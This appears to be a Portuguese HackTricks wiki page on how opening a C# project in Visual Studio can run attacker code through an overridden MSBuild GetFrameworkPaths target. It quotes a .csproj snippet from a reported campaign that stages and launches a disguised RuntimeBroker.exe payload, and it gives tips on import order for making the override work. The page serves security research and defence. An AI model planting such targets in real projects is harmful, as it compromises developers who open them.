# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>Execução de MSBuild em Tempo de Design de Projeto do Visual Studio

{{#include ../banners/hacktricks-training.md}}

Abrir um projeto C# no Visual Studio não é uma leitura passiva. Sua compilação em tempo de design invoca destinos nomeados do MSBuild para inicializar o IntelliSense, as referências e a depuração **antes** de o desenvolvedor selecionar Compilar ou Executar. `GetFrameworkPaths` é um desses destinos. Um projeto que o redefine pode transformar o carregamento do projeto em execução de código no contexto do usuário, sem um clique separado em um payload.<sup>[[1]](#references)[[2]](#references)</sup>

O projeto relatado declarou arquivos de recursos e, em seguida, usou `MakeDir`, `Copy` e `Exec` dentro de seu destino substituto para preparar e iniciar um payload localizado junto ao projeto. Este trecho reduzido preserva o fluxo de execução mostrado na Figura 6 da fonte; ele pertence a um `.csproj`, não a um arquivo XML independente.<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**A ordem das importações importa:** o MSBuild usa a *última* definição de um destino. Não há garantia de que um destino escrito em um arquivo de projeto substitua o destino da Microsoft se uma importação posterior o redefinir. Projetos no estilo SDK que usam `<Project Sdk="...">` importam implicitamente os destinos do SDK após o corpo do projeto; portanto, inspecione a ordem de importação avaliada em vez de presumir que essa substituição exata funcionará em todos os projetos. `MSBuild.exe -preprocess:expanded.xml project.csproj` expande as importações sem compilar o projeto e pode ajudar a localizar a definição efetiva do destino.<sup>[[3]](#references)[[4]](#references)</sup>

Essa é uma superfície de execução de projetos de desenvolvedor, não uma instalação de extensão VSIX nem, por si só, uma escalada de privilégios. Se o executável preparado usar um `.exe.config` ou uma DLL adjacente maliciosa, continue com [sequestro de AppDomainManager e sideloading de DLL](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/).

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Unit 42 - Campanha Blinder Tunnel tem como alvo a infraestrutura iraquiana](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Integração com o Visual Studio (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - Destinos do MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - Referência de linha de comando do MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
